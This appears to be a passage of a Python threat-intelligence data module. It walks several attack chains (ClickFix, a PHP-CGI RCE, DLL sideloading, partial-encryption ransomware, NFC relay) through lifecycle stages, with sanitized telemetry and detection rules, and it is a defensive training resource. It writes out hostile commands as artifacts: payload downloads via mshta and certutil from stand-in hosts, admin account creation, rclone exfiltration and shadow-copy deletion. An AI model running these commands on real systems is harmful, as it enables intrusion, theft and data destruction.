"""Attack Lab: curated emerging attack chains, each walked through five lifecycle stages (theory + practical).

Content rules (enforced by review, checked in tests):
  * every host is defanged or reserved (``*.example``, ``[.]``), every IP is from documentation ranges
    (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24),
  * encoded payloads are truncated and marked ``…[truncated]``; web shells and exploit strings are redacted,
  * the artifacts teach what the telemetry looks like, never how to reproduce the attack.

Entries are curated seed content (late 2026). CVE-2026-109618 (PHP2Shell) is a demo identifier. Technique ids follow
MITRE ATT&CK v17. References should be re-checked by an analyst before client use.
"""

from __future__ import annotations

STAGES = [
    ("initial_access", "Initial Access"),
    ("execution_evasion", "Execution & Evasion"),
    ("persistence_privesc", "Persistence & PrivEsc"),
    ("c2_lateral", "C2 & Lateral Movement"),
    ("impact_exfil", "Impact / Exfiltration"),
]


def _t(*pairs: str) -> list[dict]:
    return [{"id": pairs[i], "name": pairs[i + 1]} for i in range(0, len(pairs), 2)]


V1_ENTRIES: list[dict] = [  # legacy v1 content; converted to v2 below
    {
        "slug": "clickfix-stealc-asyncrat",
        "title": "ClickFix fake CAPTCHA to Stealc and AsyncRAT",
        "summary": "A fake “verify you are human” page puts a command on the clipboard and talks the user into pasting it into "
                   "Run. The user executes the loader themselves, so there is no attachment, exploit or download prompt.",
        "cves": [], "sectors": ["banking_finance", "healthcare", "technology_saas", "government", "retail", "energy_utilities"],
        "severity": "high", "first_seen": "2024-03", "status": "Widespread in 2025–2026",
        "technologies": ["ms-windows"], "actors": [],
        "references": [
            {"title": "MITRE ATT&CK T1204.004 Malicious Copy and Paste", "url": "https://attack.mitre.org/techniques/T1204/004/"},
            {"title": "Proofpoint: From Clipboard to Compromise", "url": "https://www.proofpoint.com/us/blog/threat-insight/clipboard-compromise-powershell-self-pwn"},
        ],
        "stages": [
            {"stage": "initial_access", "techniques": _t("T1204.004", "User Execution: Malicious Copy and Paste", "T1189", "Drive-by Compromise"),
             "theory": {
                 "how": "A compromised or look-alike site shows a fake CAPTCHA or browser-error page. JavaScript silently writes a command "
                        "to the clipboard and the page instructs: press Win+R, Ctrl+V, Enter. The victim runs the command with their own "
                        "privileges.",
                 "why_missed": "Nothing is downloaded through the browser and no attachment reaches the mail gateway. The process tree "
                               "starts at explorer.exe, which looks like the user typing a command, and the clipboard write is invisible.",
                 "prime_sectors": ["healthcare", "retail", "banking_finance"]},
             "practical": {
                 "artifacts": [
                     {"kind": "lure", "title": "Lure page text (sanitized)", "content":
                      "Verify you are human\n\n  1. Press  Windows + R\n  2. Press  CTRL + V\n  3. Press  Enter\n\nVerification ID: 7731-AX"},
                     {"kind": "command", "title": "Clipboard payload (defanged, non-functional)", "content":
                      "mshta hxxps://verify-cdn[.]example/captcha.hta   # I am not a robot - reCAPTCHA Verification ID: 7731"},
                 ],
                 "telemetry": [
                     {"source": "sysmon", "event_id": "1", "line": "Image=C:\\Windows\\System32\\mshta.exe ParentImage=C:\\Windows\\explorer.exe "
                      "CommandLine=\"mshta hxxps://verify-cdn[.]example/captcha.hta # I am not a robot...\" User=CORP\\j.doe"},
                     {"source": "sysmon", "event_id": "13", "line": "TargetObject=HKU\\S-1-5-21-…\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a "
                      "Details=\"mshta hxxps://verify-cdn[.]example/captcha.hta # I am not a robot\\1\""},
                 ]},
             "hunt_hints": ["explorer.exe spawning mshta/powershell/cmd with a URL or 'not a robot' text in the command line",
                            "RunMRU values containing URLs or CAPTCHA wording"]},
            {"stage": "execution_evasion", "techniques": _t("T1218.005", "System Binary Proxy Execution: Mshta", "T1059.001", "PowerShell",
                                                           "T1027", "Obfuscated Files or Information"),
             "theory": {
                 "how": "mshta.exe fetches an HTA that launches hidden, encoded PowerShell. The script downloads a ZIP to %TEMP%, unpacks "
                        "a signed-looking executable and runs the stealer in memory.",
                 "why_missed": "mshta and PowerShell are signed Microsoft binaries. The payload stays base64-encoded until runtime, and "
                               "the staging server is fresh, so URL reputation and hash blocklists have nothing to match.",
                 "prime_sectors": ["technology_saas", "government"]},
             "practical": {
                 "artifacts": [{"kind": "command", "title": "Encoded PowerShell (truncated)", "content":
                                "powershell.exe -w h -nop -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA…[truncated]"}],
                 "telemetry": [
                     {"source": "sysmon", "event_id": "1", "line": "Image=…\\powershell.exe ParentImage=…\\mshta.exe CommandLine=\"powershell.exe -w h -nop -ep bypass -enc SQBFAFgA…\""},
                     {"source": "security", "event_id": "4104", "line": "ScriptBlockText=\"$u='hxxps://cdn-sync[.]example/a.zip'; … Expand-Archive … Start-Process $env:TEMP\\upd\\Setup.exe\""},
                     {"source": "sysmon", "event_id": "3", "line": "Image=…\\powershell.exe DestinationIp=198.51.100.24 DestinationPort=443 Initiated=true"},
                 ]},
             "hunt_hints": ["mshta.exe spawning powershell.exe", "PowerShell -enc launched by mshta or explorer",
                            "Script block logs with Expand-Archive and Start-Process from %TEMP%"]},
            {"stage": "persistence_privesc", "techniques": _t("T1547.001", "Registry Run Keys / Startup Folder", "T1053.005", "Scheduled Task"),
             "theory": {
                 "how": "AsyncRAT copies itself to %APPDATA% under a plausible name and registers a Run key or a logon scheduled task. "
                        "Privilege escalation is rarely needed: the stealer works with the user's own access to browser profiles.",
                 "why_missed": "Run keys under HKCU need no admin rights and are written by many legitimate updaters. Names such as "
                               "\"OneDriveSync\" blend in.",
                 "prime_sectors": ["banking_finance", "retail"]},
             "practical": {
                 "artifacts": [{"kind": "file", "title": "Persistence entry", "content":
                                "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync = \"%APPDATA%\\Synaptics\\svchost.exe\""}],
                 "telemetry": [
                     {"source": "sysmon", "event_id": "13", "line": "TargetObject=HKU\\…\\CurrentVersion\\Run\\OneDriveSync Details=C:\\Users\\j.doe\\AppData\\Roaming\\Synaptics\\svchost.exe"},
                     {"source": "security", "event_id": "4698", "line": "TaskName=\\MicrosoftEdgeUpdateCore Command=C:\\Users\\j.doe\\AppData\\Roaming\\Synaptics\\svchost.exe Trigger=Logon"},
                 ]},
             "hunt_hints": ["Run keys pointing to svchost.exe or other system binary names outside System32",
                            "Scheduled tasks whose action path is under AppData"]},
            {"stage": "c2_lateral", "techniques": _t("T1071.001", "Application Layer Protocol: Web Protocols", "T1573", "Encrypted Channel"),
             "theory": {
                 "how": "AsyncRAT keeps a TLS session to its controller on a high port. Stealc posts collected data to a /c2sock-style "
                        "path over HTTP. Lateral movement is usually done later by a buyer of the access.",
                 "why_missed": "TLS on non-standard ports from user workstations is common in poorly segmented networks, and the "
                               "controller certificate is self-signed but never inspected.",
                 "prime_sectors": ["healthcare", "government"]},
             "practical": {
                 "artifacts": [{"kind": "http", "title": "Stealc check-in (sanitized)", "content":
                                "POST /c2sock HTTP/1.1\nHost: 203.0.113.50\nContent-Type: application/x-www-form-urlencoded\n\nhwid=…&build=…&data=UEsDBBQAAAAI…[truncated]"}],
                 "telemetry": [
                     {"source": "sysmon", "event_id": "3", "line": "Image=…\\Roaming\\Synaptics\\svchost.exe DestinationIp=203.0.113.50 DestinationPort=7707"},
                     {"source": "proxy", "line": "POST http://203.0.113.50/c2sock 200 bytes_out=1844211 ua=\"-\""},
                 ]},
             "hunt_hints": ["Processes in AppData connecting to raw IPs on 6606 / 7707 / 8808", "HTTP POST to /c2sock or similar with large bodies"]},
            {"stage": "impact_exfil", "techniques": _t("T1555.003", "Credentials from Web Browsers", "T1539", "Steal Web Session Cookie",
                                                       "T1041", "Exfiltration Over C2 Channel"),
             "theory": {
                 "how": "Stealc copies browser credential and cookie databases, crypto wallets and VPN profiles, zips them and uploads "
                        "them. Stolen session cookies let attackers skip MFA on SaaS and VPN portals.",
                 "why_missed": "Reading browser files from the user's own profile needs no privileges. Session replay from a new IP looks "
                               "like a user who moved, unless sign-in risk is correlated.",
                 "prime_sectors": ["banking_finance", "technology_saas"]},
             "practical": {
                 "artifacts": [{"kind": "file", "title": "Files accessed", "content":
                                "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data\n%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Network\\Cookies"}],
                 "telemetry": [
                     {"source": "edr", "line": "FileRead process=svchost.exe (AppData) path=…\\Chrome\\User Data\\Default\\Login Data"},
                     {"source": "web", "line": "Okta sign-in: same session cookie reused from 192.0.2.77 (new ASN) 14 min after workstation infection"},
                 ]},
             "hunt_hints": ["Non-browser processes reading Login Data / Cookies", "Session reuse from a new ASN shortly after an endpoint alert"]},
        ],
        "hunt_queries": [
            {"category": "edr_process", "language": "spl", "title": "Run-dialog execution of mshta / PowerShell with URLs",
             "body": "{src:edr_process} earliest=-7d parent_process_name=\"explorer.exe\" process_name IN (\"mshta.exe\",\"powershell.exe\",\"cmd.exe\")\n"
                     "  (process=\"*http*\" OR process=\"*robot*\" OR process=\"*-enc*\")\n| stats count values(process) AS cmd BY host user"},
            {"category": "edr_process", "language": "sigma", "title": "ClickFix: explorer spawning mshta with URL",
             "body": "title: ClickFix Run-dialog execution\nstatus: experimental\nlogsource:\n  category: process_creation\n  product: windows\n"
                     "detection:\n  selection:\n    ParentImage|endswith: '\\explorer.exe'\n    Image|endswith:\n      - '\\mshta.exe'\n      - '\\powershell.exe'\n"
                     "    CommandLine|contains:\n      - 'http'\n      - 'robot'\n  condition: selection\nlevel: high\ntags:\n  - attack.t1204.004"},
        ],
        "telemetry_categories": ["edr_process", "edr_network"],
    },
    {
        "slug": "php2shell-runtime-rce",
        "title": "PHP2Shell unauthenticated runtime RCE",
        "summary": "Crafted query strings reach the PHP runtime as command-line options on Windows PHP-CGI deployments, giving "
                   "unauthenticated code execution as the web server account. Used to drop web shells and miners at scale.",
        "cves": ["CVE-2026-109618"], "sectors": ["government", "retail", "technology_saas"],
        "severity": "critical", "first_seen": "2026-10", "status": "Mass exploitation (demo identifier)",
        "technologies": ["php", "ms-windows"], "actors": [],
        "references": [{"title": "MITRE ATT&CK T1190 Exploit Public-Facing Application", "url": "https://attack.mitre.org/techniques/T1190/"}],
        "stages": [
            {"stage": "initial_access", "techniques": _t("T1190", "Exploit Public-Facing Application"),
             "theory": {
                 "how": "On some code pages the web server converts a special character in the query string into a dash before handing "
                        "it to php-cgi. The attacker smuggles runtime options (for example, include settings) into the PHP process and "
                        "runs PHP sent in the request body. No credentials are needed.",
                 "why_missed": "The request is a normal-looking GET/POST to an existing PHP endpoint; WAF rules keyed on literal dashes "
                               "never see one, because the conversion happens after the WAF.",
                 "prime_sectors": ["government", "retail"]},
             "practical": {
                 "artifacts": [{"kind": "http", "title": "Exploit request shape (redacted)", "content":
                                "POST /cgi-bin/php-cgi.exe?%AD<runtime-option>=<value>+%AD<runtime-option>=<value> HTTP/1.1\n"
                                "Host: portal.agency[.]example\nContent-Type: application/x-www-form-urlencoded\n\n<?php /* payload redacted */ ?>"}],
                 "telemetry": [
                     {"source": "web", "line": "198.51.100.61 - - [27/Nov/2026:03:14:07 +0000] \"POST /cgi-bin/php-cgi.exe?%AD…[redacted] HTTP/1.1\" 200 112 \"-\" \"python-requests/2.32\""},
                 ]},
             "hunt_hints": ["Requests to php-cgi.exe, or any PHP URL whose query string contains %AD", "python-requests or Go-http-client hitting PHP endpoints with POST"]},
            {"stage": "execution_evasion", "techniques": _t("T1059.003", "Windows Command Shell", "T1505.003", "Web Shell"),
             "theory": {
                 "how": "The injected PHP runs whoami and ipconfig, then writes a small web shell into a writable web directory under a "
                        "cache-like name so the attacker no longer needs the vulnerability.",
                 "why_missed": "php-cgi.exe spawning a shell is rare but rarely monitored on web servers that lack an EDR agent; the "
                               "web shell is tiny and named like application cache.",
                 "prime_sectors": ["government", "technology_saas"]},
             "practical": {
                 "artifacts": [{"kind": "file", "title": "Dropped web shell (redacted)", "content":
                                "C:\\inetpub\\wwwroot\\wp-content\\cache\\wp-cache.php\n<?php /* one-line web shell body redacted */ ?>"}],
                 "telemetry": [
                     {"source": "sysmon", "event_id": "1", "line": "Image=C:\\Windows\\System32\\cmd.exe ParentImage=C:\\php\\php-cgi.exe CommandLine=\"cmd /c whoami & ipconfig /all\""},
                     {"source": "sysmon", "event_id": "11", "line": "Image=C:\\php\\php-cgi.exe TargetFilename=C:\\inetpub\\wwwroot\\wp-content\\cache\\wp-cache.php"},
                 ]},
             "hunt_hints": ["php-cgi.exe or w3wp.exe spawning cmd/powershell", "New .php files in cache/upload directories"]},
            {"stage": "persistence_privesc", "techniques": _t("T1136.001", "Create Account: Local Account", "T1068", "Exploitation for Privilege Escalation"),
             "theory": {
                 "how": "With the web shell in place the attacker adds a local administrator (when the service account allows it) or "
                        "uses a public privilege-escalation tool against unpatched Windows to reach SYSTEM.",
                 "why_missed": "Account creation on a standalone web server rarely feeds the SIEM, and the server is often excluded from "
                               "domain monitoring.",
                 "prime_sectors": ["government", "retail"]},
             "practical": {
                 "artifacts": [{"kind": "command", "title": "Account creation", "content": "net user svc_backup <redacted> /add && net localgroup administrators svc_backup /add"}],
                 "telemetry": [{"source": "security", "event_id": "4720", "line": "TargetUserName=svc_backup SubjectUserName=IUSR Workstation=WEB-02"},
                               {"source": "security", "event_id": "4732", "line": "MemberName=svc_backup TargetUserName=Administrators"}]},
             "hunt_hints": ["Local accounts created by IUSR / IIS AppPool identities", "4732 additions to Administrators on web servers"]},
            {"stage": "c2_lateral", "techniques": _t("T1105", "Ingress Tool Transfer", "T1021.001", "Remote Desktop Protocol"),
             "theory": {
                 "how": "The web shell pulls a beacon or a miner with certutil or PowerShell; RDP is opened for the new account. From "
                        "the DMZ the attacker probes internal subnets for SMB and RDP.",
                 "why_missed": "Downloads by certutil look like certificate updates; DMZ-to-internal RDP is often allowed for administration.",
                 "prime_sectors": ["government"]},
             "practical": {
                 "artifacts": [{"kind": "command", "title": "Tool download (defanged)", "content": "certutil -urlcache -f hxxp://203.0.113.88/upd.exe C:\\Windows\\Temp\\upd.exe"}],
                 "telemetry": [{"source": "sysmon", "event_id": "1", "line": "Image=…\\certutil.exe CommandLine=\"certutil -urlcache -f hxxp://203.0.113.88/upd.exe …\""},
                               {"source": "security", "event_id": "4624", "line": "LogonType=10 TargetUserName=svc_backup IpAddress=198.51.100.61"}]},
             "hunt_hints": ["certutil -urlcache with an http URL", "RDP logons (type 10) by accounts created in the last 7 days"]},
            {"stage": "impact_exfil", "techniques": _t("T1496", "Resource Hijacking", "T1486", "Data Encrypted for Impact"),
             "theory": {
                 "how": "Mass-exploitation crews install crypto miners; targeted operators steal data from the web app's database "
                        "and may stage ransomware via the DMZ foothold.",
                 "why_missed": "A miner shows up only as CPU load; database dumps go out over the same HTTPS the site serves.",
                 "prime_sectors": ["retail", "technology_saas"]},
             "practical": {
                 "artifacts": [{"kind": "file", "title": "Miner config (sanitized)", "content": "{\"pool\": \"pool.mining[.]example:443\", \"user\": \"<wallet redacted>\", \"tls\": true}"}],
                 "telemetry": [{"source": "edr", "line": "Process=C:\\Windows\\Temp\\upd.exe cpu=96% connections=pool.mining[.]example:443"}]},
             "hunt_hints": ["Sustained high CPU from binaries in Windows\\Temp", "Outbound TLS to mining pools from web servers"]},
        ],
        "hunt_queries": [
            {"category": "web_access", "language": "spl", "title": "Runtime-option smuggling in PHP requests",
             "body": "{src:web_access} earliest=-14d (uri_path=\"*php-cgi*\" OR uri_query=\"*%AD*\")\n| stats count values(uri_query) AS q values(useragent) AS ua BY clientip"},
            {"category": "edr_process", "language": "sigma", "title": "PHP runtime spawning a shell",
             "body": "title: PHP-CGI spawning a shell\nstatus: experimental\nlogsource:\n  category: process_creation\n  product: windows\n"
                     "detection:\n  selection:\n    ParentImage|endswith: '\\php-cgi.exe'\n    Image|endswith:\n      - '\\cmd.exe'\n      - '\\powershell.exe'\n"
                     "  condition: selection\nlevel: critical\ntags:\n  - attack.t1190\n  - attack.t1505.003"},
        ],
        "telemetry_categories": ["web_access", "edr_process"],
    },
    {
        "slug": "trojanized-dev-installer-sideloading",
        "title": "Trojanized developer installer with DLL sideloading",
        "summary": "Search ads and look-alike download sites serve a genuine, signed developer-tool installer bundled with a "
                   "malicious DLL. The signed program loads the DLL from its own folder, so the malware runs inside a trusted process.",
        "cves": [], "sectors": ["technology_saas", "banking_finance", "government"],
        "severity": "high", "first_seen": "2025-06", "status": "Active malvertising campaigns",
        "technologies": ["ms-windows"], "actors": [],
        "references": [{"title": "MITRE ATT&CK T1574.002 DLL Side-Loading", "url": "https://attack.mitre.org/techniques/T1574/002/"},
                       {"title": "MITRE ATT&CK T1583.008 Malvertising", "url": "https://attack.mitre.org/techniques/T1583/008/"}],
        "stages": [
            {"stage": "initial_access", "techniques": _t("T1583.008", "Acquire Infrastructure: Malvertising", "T1204.002", "User Execution: Malicious File"),
             "theory": {
                 "how": "Developers search for a popular tool; a paid ad above the real result leads to a cloned download page that "
                        "serves a ZIP containing the legitimate signed installer plus an extra DLL.",
                 "why_missed": "The executable's signature is valid and its hash is the vendor's own, so reputation checks pass. Only "
                               "the extra DLL is malicious.",
                 "prime_sectors": ["technology_saas"]},
             "practical": {
                 "artifacts": [{"kind": "lure", "title": "Ad landing page (defanged)", "content": "hxxps://devtool-download[.]example/windows/latest\n“Official installer · v8.6.4 · Verified”"},
                               {"kind": "file", "title": "Archive contents", "content": "DevTool-8.6.4.zip\n ├─ DevTool.exe        (validly signed by the vendor)\n └─ version.dll        (unsigned, 1.9 MB)"}],
                 "telemetry": [{"source": "proxy", "line": "GET hxxps://devtool-download[.]example/windows/DevTool-8.6.4.zip 200 referer=googleadservices"},
                               {"source": "sysmon", "event_id": "11", "line": "TargetFilename=C:\\Users\\dev1\\Downloads\\DevTool-8.6.4\\version.dll"}]},
             "hunt_hints": ["Downloads of installers from domains first seen in the last 30 days", "ZIPs pairing a signed EXE with version.dll / winhttp.dll"]},
            {"stage": "execution_evasion", "techniques": _t("T1574.002", "Hijack Execution Flow: DLL Side-Loading", "T1027.007", "Dynamic API Resolution"),
             "theory": {
                 "how": "Windows searches the application's own folder before System32 for many DLLs. The signed EXE loads the planted "
                        "version.dll, which forwards real exports to the system copy and starts the loader in a thread.",
                 "why_missed": "The process image, parent and signature are all legitimate. Many EDR allow-lists trust signed vendor "
                               "binaries.",
                 "prime_sectors": ["technology_saas", "banking_finance"]},
             "practical": {
                 "artifacts": [],
                 "telemetry": [{"source": "sysmon", "event_id": "7", "line": "Image=C:\\Users\\dev1\\Downloads\\DevTool-8.6.4\\DevTool.exe ImageLoaded=C:\\Users\\dev1\\Downloads\\DevTool-8.6.4\\version.dll Signed=false"}]},
             "hunt_hints": ["Sysmon 7: signed processes loading unsigned system-named DLLs from user-writable paths"]},
            {"stage": "persistence_privesc", "techniques": _t("T1547.001", "Registry Run Keys / Startup Folder", "T1543.003", "Windows Service"),
             "theory": {
                 "how": "The loader copies the EXE+DLL pair to %LOCALAPPDATA%\\<Vendor>\\ and registers a Run key, so every logon "
                        "repeats the sideload. On admin workstations it installs a service instead.",
                 "why_missed": "The persisted binary is still the vendor's signed EXE; autoruns review sees a known publisher.",
                 "prime_sectors": ["technology_saas"]},
             "practical": {"artifacts": [{"kind": "file", "title": "Persisted pair", "content": "%LOCALAPPDATA%\\DevTool\\DevTool.exe\n%LOCALAPPDATA%\\DevTool\\version.dll"}],
                           "telemetry": [{"source": "sysmon", "event_id": "13", "line": "TargetObject=HKU\\…\\Run\\DevToolUpdater Details=C:\\Users\\dev1\\AppData\\Local\\DevTool\\DevTool.exe --silent"}]},
             "hunt_hints": ["Run keys launching vendor binaries from AppData with unusual arguments"]},
            {"stage": "c2_lateral", "techniques": _t("T1102", "Web Service", "T1552.004", "Unsecured Credentials: Private Keys"),
             "theory": {
                 "how": "C2 traffic goes to cloud storage or a CDN-fronted domain. The operator harvests SSH keys, cloud CLI "
                        "credentials and Git tokens from the developer's profile and uses them to reach build systems.",
                 "why_missed": "Traffic to major cloud providers is allowed by default; stolen tokens are used from the cloud, not "
                               "from the infected host.",
                 "prime_sectors": ["technology_saas"]},
             "practical": {"artifacts": [{"kind": "file", "title": "Files collected", "content": "~\\.ssh\\id_ed25519\n~\\.aws\\credentials\n~\\.git-credentials"}],
                           "telemetry": [{"source": "edr", "line": "FileRead process=DevTool.exe path=C:\\Users\\dev1\\.aws\\credentials"},
                                         {"source": "web", "line": "GitHub audit: token ghp_…[redacted] used from 192.0.2.140 (new IP) to clone 41 repos"}]},
             "hunt_hints": ["Non-terminal processes reading .ssh / .aws / .git-credentials", "Bulk repository clones from new IPs"]},
            {"stage": "impact_exfil", "techniques": _t("T1213.003", "Code Repositories", "T1195.002", "Compromise Software Supply Chain"),
             "theory": {
                 "how": "Source code and secrets are exfiltrated; with CI access the attacker can plant code in a product release, "
                        "turning one infected laptop into a supply-chain incident.",
                 "why_missed": "Clones and CI changes look like normal developer activity unless volume and origin are baselined.",
                 "prime_sectors": ["technology_saas", "government"]},
             "practical": {"artifacts": [], "telemetry": [{"source": "web", "line": "CI pipeline edited by dev1 from 192.0.2.140 at 02:41 UTC: new step 'curl …[redacted] | sh'"}]},
             "hunt_hints": ["CI configuration changes outside working hours or from new IPs"]},
        ],
        "hunt_queries": [
            {"category": "edr_process", "language": "sigma", "title": "Unsigned system-named DLL loaded from user-writable path",
             "body": "title: DLL side-loading from user-writable folder\nstatus: experimental\nlogsource:\n  category: image_load\n  product: windows\n"
                     "detection:\n  selection:\n    ImageLoaded|endswith:\n      - '\\version.dll'\n      - '\\winhttp.dll'\n    ImageLoaded|contains:\n      - '\\Downloads\\'\n      - '\\AppData\\'\n"
                     "    Signed: 'false'\n  condition: selection\nlevel: high\ntags:\n  - attack.t1574.002"},
        ],
        "telemetry_categories": ["edr_process", "edr_network"],
    },
    {
        "slug": "partial-encryption-ransomware",
        "title": "Partial-encryption ransomware",
        "summary": "Operators encrypt only part of each file, for example every few megabytes, so a whole estate is unusable in "
                   "minutes. The few disk writes slip under detections that count encrypted bytes or watch file entropy.",
        "cves": [], "sectors": ["healthcare", "energy_utilities", "retail", "government", "banking_finance"],
        "severity": "critical", "first_seen": "2022-08", "status": "Standard in major ransomware families",
        "technologies": ["vpn", "ms-windows", "vmware-vcenter"], "actors": ["ALPHV", "Black Basta", "Akira", "Qilin"],
        "references": [{"title": "MITRE ATT&CK T1486 Data Encrypted for Impact", "url": "https://attack.mitre.org/techniques/T1486/"},
                       {"title": "SentinelLabs: ransomware developers turn to intermittent encryption",
                        "url": "https://www.sentinelone.com/labs/crimeware-trends-ransomware-developers-turn-to-intermittent-encryption-to-evade-detection/"}],
        "stages": [
            {"stage": "initial_access", "techniques": _t("T1133", "External Remote Services", "T1078", "Valid Accounts"),
             "theory": {"how": "Initial access brokers sell VPN or Citrix credentials harvested by infostealers, or the crew sprays "
                               "passwords against VPN portals without MFA.",
                        "why_missed": "The logon is valid; without MFA and impossible-travel checks it is just another remote user.",
                        "prime_sectors": ["healthcare", "energy_utilities"]},
             "practical": {"artifacts": [], "telemetry": [{"source": "web", "line": "VPN: user a.smith authenticated from 198.51.100.200 (hosting ASN) 03:12 UTC, MFA=not enrolled"}]},
             "hunt_hints": ["VPN logons from hosting providers or without MFA", "First-time source countries for privileged users"]},
            {"stage": "execution_evasion", "techniques": _t("T1562.001", "Impair Defenses: Disable or Modify Tools", "T1068", "Exploitation for Privilege Escalation"),
             "theory": {"how": "The crew brings a signed but vulnerable driver (BYOVD) to kill EDR processes from the kernel, then runs "
                               "tools freely.",
                        "why_missed": "The driver is legitimately signed; EDR goes silent rather than alerting, and a quiet sensor is "
                                      "rarely treated as an incident.",
                        "prime_sectors": ["healthcare"]},
             "practical": {"artifacts": [{"kind": "command", "title": "Driver service (sanitized)", "content": "sc create kprocx type= kernel binPath= C:\\Windows\\Temp\\kprocx.sys"}],
                           "telemetry": [{"source": "security", "event_id": "7045", "line": "ServiceName=kprocx ImagePath=C:\\Windows\\Temp\\kprocx.sys ServiceType=kernel mode driver"},
                                         {"source": "edr", "line": "Sensor heartbeat lost on 37 hosts within 4 minutes"}]},
             "hunt_hints": ["Kernel driver services from Temp or user folders", "Many EDR sensors going offline at once"]},
            {"stage": "persistence_privesc", "techniques": _t("T1558.003", "Kerberoasting", "T1003.001", "LSASS Memory"),
             "theory": {"how": "Service-account tickets are requested and cracked offline; LSASS dumps on jump hosts give domain admin.",
                        "why_missed": "Ticket requests are normal Kerberos traffic; only volume and RC4 encryption stand out.",
                        "prime_sectors": ["government", "banking_finance"]},
             "practical": {"artifacts": [], "telemetry": [{"source": "security", "event_id": "4769", "line": "ServiceName=svc_sql TicketEncryptionType=0x17 (RC4) Client=10.0.4.21 (x212 in 5 min)"}]},
             "hunt_hints": ["Bursts of 4769 with RC4 (0x17) from one host"]},
            {"stage": "c2_lateral", "techniques": _t("T1570", "Lateral Tool Transfer", "T1567.002", "Exfiltration to Cloud Storage"),
             "theory": {"how": "rclone copies file shares to cloud storage for double extortion; the encryptor is pushed by PsExec or "
                               "Group Policy, and ESXi hosts are hit through vCenter.",
                        "why_missed": "rclone traffic is HTTPS to a mainstream cloud provider; GPO deployment looks like IT.",
                        "prime_sectors": ["healthcare", "retail"]},
             "practical": {"artifacts": [{"kind": "command", "title": "Exfil (sanitized)", "content": "rclone.exe copy \\\\fs01\\finance remote:bkp --transfers 32 --max-age 2y   # config redacted"}],
                           "telemetry": [{"source": "sysmon", "event_id": "1", "line": "Image=C:\\ProgramData\\rc\\rclone.exe CommandLine=\"rclone.exe copy \\\\fs01\\finance remote:bkp --transfers 32\""}]},
             "hunt_hints": ["rclone / MEGAsync binaries renamed or in ProgramData", "Large outbound transfers from file servers"]},
            {"stage": "impact_exfil", "techniques": _t("T1486", "Data Encrypted for Impact", "T1490", "Inhibit System Recovery"),
             "theory": {"how": "The encryptor writes only some blocks per file (intermittent or partial encryption), deletes shadow "
                               "copies and renames files. A file server is unusable in minutes.",
                        "why_missed": "Fewer bytes written means no write-volume or entropy spike for behaviour detections to catch; "
                                      "by the time files are renamed it is too late.",
                        "prime_sectors": ["healthcare", "energy_utilities", "retail"]},
             "practical": {"artifacts": [{"kind": "command", "title": "Recovery inhibition", "content": "vssadmin delete shadows /all /quiet\nwbadmin delete catalog -quiet"}],
                           "telemetry": [{"source": "sysmon", "event_id": "1", "line": "Image=…\\vssadmin.exe CommandLine=\"vssadmin delete shadows /all /quiet\" ParentImage=…\\enc.exe"},
                                         {"source": "sysmon", "event_id": "11", "line": "TargetFilename=\\\\fs01\\finance\\Q3-forecast.xlsx.k7x2 (x18,420 in 6 min)"}]},
             "hunt_hints": ["vssadmin / wbadmin deletion", "Mass renames to a new extension from one process"]},
        ],
        "hunt_queries": [
            {"category": "edr_process", "language": "spl", "title": "Shadow-copy deletion and mass renames",
             "body": "{src:edr_process} earliest=-1d (process=\"*vssadmin*delete*shadows*\" OR process=\"*wbadmin*delete*catalog*\")\n| stats count values(process) AS cmd BY host parent_process_name"},
            {"category": "windows_security", "language": "sigma", "title": "Kerberoasting burst (RC4 TGS)",
             "body": "title: RC4 service ticket requests\nstatus: experimental\nlogsource:\n  product: windows\n  service: security\n"
                     "detection:\n  selection:\n    EventID: 4769\n    TicketEncryptionType: '0x17'\n  condition: selection\nlevel: medium\ntags:\n  - attack.t1558.003"},
        ],
        "telemetry_categories": ["edr_process", "windows_security", "firewall"],
    },
    {
        "slug": "nfc-relay-banking-trojan",
        "title": "NFC relay mobile banking trojan",
        "summary": "A smishing lure installs a fake banking app that asks the victim to tap their card on the phone and enter "
                   "the PIN. The app relays the card's NFC traffic to an accomplice, who withdraws cash at an ATM with a cloned "
                   "virtual card.",
        "cves": [], "sectors": ["banking_finance", "retail"],
        "severity": "high", "first_seen": "2024-08", "status": "Spreading across EU and LATAM banks",
        "technologies": ["android", "mobile-banking"], "actors": [],
        "references": [{"title": "MITRE ATT&CK Mobile T1660 Phishing", "url": "https://attack.mitre.org/techniques/T1660/"},
                       {"title": "ESET: NGate Android malware relays NFC traffic", "url": "https://www.welivesecurity.com/en/eset-research/ngate-android-malware-relays-nfc-traffic-steal-cash/"}],
        "stages": [
            {"stage": "initial_access", "techniques": _t("T1660", "Phishing (Mobile)", "T1476", "Deliver Malicious App via Other Means"),
             "theory": {"how": "An SMS claims the card is blocked and links to a page that installs a web app or sideloads an APK "
                               "branded as the bank.",
                        "why_missed": "The attack happens on a personal phone outside corporate controls; the bank sees nothing until "
                                      "the fraudulent withdrawal.",
                        "prime_sectors": ["banking_finance"]},
             "practical": {"artifacts": [{"kind": "lure", "title": "Smishing text (defanged)", "content": "BANK: Your card ending 4471 is suspended. Verify now to avoid loss: hxxps://bank-secure-verify[.]example/app"}],
                           "telemetry": [{"source": "proxy", "line": "GET hxxps://bank-secure-verify[.]example/app/BankSecure.apk 200 ua=\"Mozilla/5.0 (Linux; Android 14)\""}]},
             "hunt_hints": ["APK downloads from look-alike bank domains", "New domains with 'bank' + 'verify/secure' registered this week"]},
            {"stage": "execution_evasion", "techniques": _t("T1417", "Input Capture", "T1406", "Obfuscated Files or Information"),
             "theory": {"how": "The app imitates the bank's UI, asks for the PIN and to “verify” the card by holding it to the phone, "
                               "while the NFC relay component starts.",
                        "why_missed": "Mobile AV rarely flags fresh sideloaded APKs; the user believes the bank requested the tap.",
                        "prime_sectors": ["banking_finance"]},
             "practical": {"artifacts": [], "telemetry": [{"source": "edr", "line": "MTD: app com.banksecure.verify installed from unknown source, permissions NFC, INTERNET"}]},
             "hunt_hints": ["MTD/MDM: sideloaded apps requesting NFC permission"]},
            {"stage": "persistence_privesc", "techniques": _t("T1624.001", "Event Triggered Execution: Broadcast Receivers", "T1626.001", "Abuse Elevation Control: Device Administrator"),
             "theory": {"how": "Some variants request accessibility or device-admin rights to resist removal and read on-screen OTPs.",
